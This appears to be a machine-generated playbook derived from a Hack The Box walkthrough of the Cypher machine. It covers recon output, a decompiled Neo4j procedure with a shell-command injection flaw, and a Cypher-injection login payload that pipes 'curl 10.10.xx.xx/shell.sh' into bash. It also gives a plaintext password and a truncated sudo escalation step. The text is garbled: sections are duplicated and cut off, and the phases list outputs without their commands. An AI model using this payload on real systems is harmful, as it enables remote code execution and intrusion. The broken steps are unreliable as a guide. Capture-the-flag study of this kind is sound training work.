# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-623E76625F71B126`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Medium/Cypher/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Cypher/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon Seems like nothing interesting here. Page check In this place, /testing would be interesting here. Then we can get the jar file here, we can use jd-gui to decompile it The injection point is here: String[] command = new String[]{"/bin/sh", "-c", "curl -s -o /dev/null --connect-timeout 1 -w %{http_code} " + url}; In summary, the code is used to make an HTTP request and return the HTTP status code, which is a good attack vector for us. Then remember make your own shell.sh and open the netcat to listen the port Finally, we can get the user shell as neo4j 2, shell as graphasm Very luckily, we can login to graphasm by using the password before cU4btyib.20xtCMCXkBmerhK 3, shell as root For privilege escalation, while logged in as the graphasm user, using "sudo -l" we see that we can execute a binary as root. Just run this command to obtain the root.txt: sudo /usr/local/bin/bbot -cy /ro

## Concept

1,Recon Seems like nothing interesting here. Page check In this place, /testing would be interesting here. Then we can get the jar file here, we can use jd-gui to decompile it The injection point is here: String[] command = new String[]{"/bin/sh", "-c", "curl -s -o /dev/null --connect-timeout 1 -w %{http_code} " + url}; In summary, the code is used to make an HTTP request and return the HTTP status code, which is a good attack vector for us. Then remember make your own shell.sh and open the netcat to listen the port Finally, we can get the user shell as neo4j 2, shell as graphasm Very luckily, we can login to graphasm by using the password before cU4btyib.20xtCMCXkBmerhK 3, shell as root For privilege escalation, while logged in as the graphasm user, using "sudo -l" we see that we can execute a binary as root. Just run this command to obtain the root.txt: sudo /usr/local/bin/bbot -cy /ro

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, netcat, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 be:68:db:82:8e:63:32:45:54:46:b7:08:7b:3b:52:b0 (ECDSA)
|_  256 e5:5b:34:f5:54:43:93:f8:7e:b6:69:4c:ac:d6:3d:23 (ED25519)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://cypher.htb/
|_http-server-header: nginx/1.24.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** http://cypher.htb/ [200 OK] Bootstrap, Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][nginx/1.24.0 (Ubuntu)], IP[{target_ip}], JQuery[3.6.1], Script, Title[GRAPH ASM], nginx[1.24.0]

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
about                   [Status: 200, Size: 4986, Words: 1117, Lines: 179, Duration: 26ms]
api                     [Status: 307, Size: 0, Words: 1, Lines: 1, Duration: 43ms]
demo                    [Status: 307, Size: 0, Words: 1, Lines: 1, Duration: 58ms]
index                   [Status: 200, Size: 4562, Words: 1285, Lines: 163, Duration: 30ms]
index.html              [Status: 200, Size: 4562, Words: 1285, Lines: 163, Duration: 30ms]
login                   [Status: 200, Size: 3671, Words: 863, Lines: 127, Duration: 40ms]
testing                 [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 28ms]

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
public class CustomFunctions {  
  @Procedure(name = "custom.getUrlStatusCode", mode = Mode.READ)  
  @Description("Returns the HTTP status code for the given URL as a string")  
  public Stream getUrlStatusCode(@Name("url") String url) throws Exception {  
    if (!url.toLowerCase().startsWith("http://") && !url.toLowerCase().startsWith("https://"))  
      url = "https://" + url;   
    String[] command = { "/bin/sh", "-c", "curl -s -o /dev/null --connect-timeout 1 -w %{http_code} " + url };  
    System.out.println("Command: " + Arrays.toString((Object[])command));  
    Process process = Runtime.getRuntime().exec(command);  
    BufferedReader inputReader = new BufferedReader(new InputStreamReader(process.getInputStream()));  
    BufferedReader errorReader = new BufferedReader(new InputStreamReader(process.getErrorStream()));  
    StringBuilder errorOutput = new StringBuilder();  
    String line;  
    while ((line = errorReader.readLine()) != null)  
      errorOutput.append(line).append("\n");   
    String statusCode = inputReader.readLine();  
    System.out.println("Status code: " + statusCode);  
    boolean exited = process.waitFor(10L, TimeUnit.SECONDS)

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** {"username":"admin' return h.value as a UNION CALL custom.getUrlStatusCode(\"cypher.com;curl 10.10.xx.xx/shell.sh|bash;#\") YIELD statusCode AS a RETURN a;//","password":"Password123"}

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** POST /api/auth HTTP/1.1
Host: cypher.htb
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/json
X-Requested-With: XMLHttpRequest
Content-Length: 29
Origin: http://cypher.htb
DNT: 1
Sec-GPC: 1
Connection: close
Referer: http://cypher.htb/login
Priority: u=0

{"username":"admin' return h.value as a UNION CALL custom.getUrlStatusCode(\"cypher.com;curl {target_ip}/shell.sh|bash;#\") YIELD statusCode AS a RETURN a;//","password":"Password123"}

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Medium/Cypher/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Cypher/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
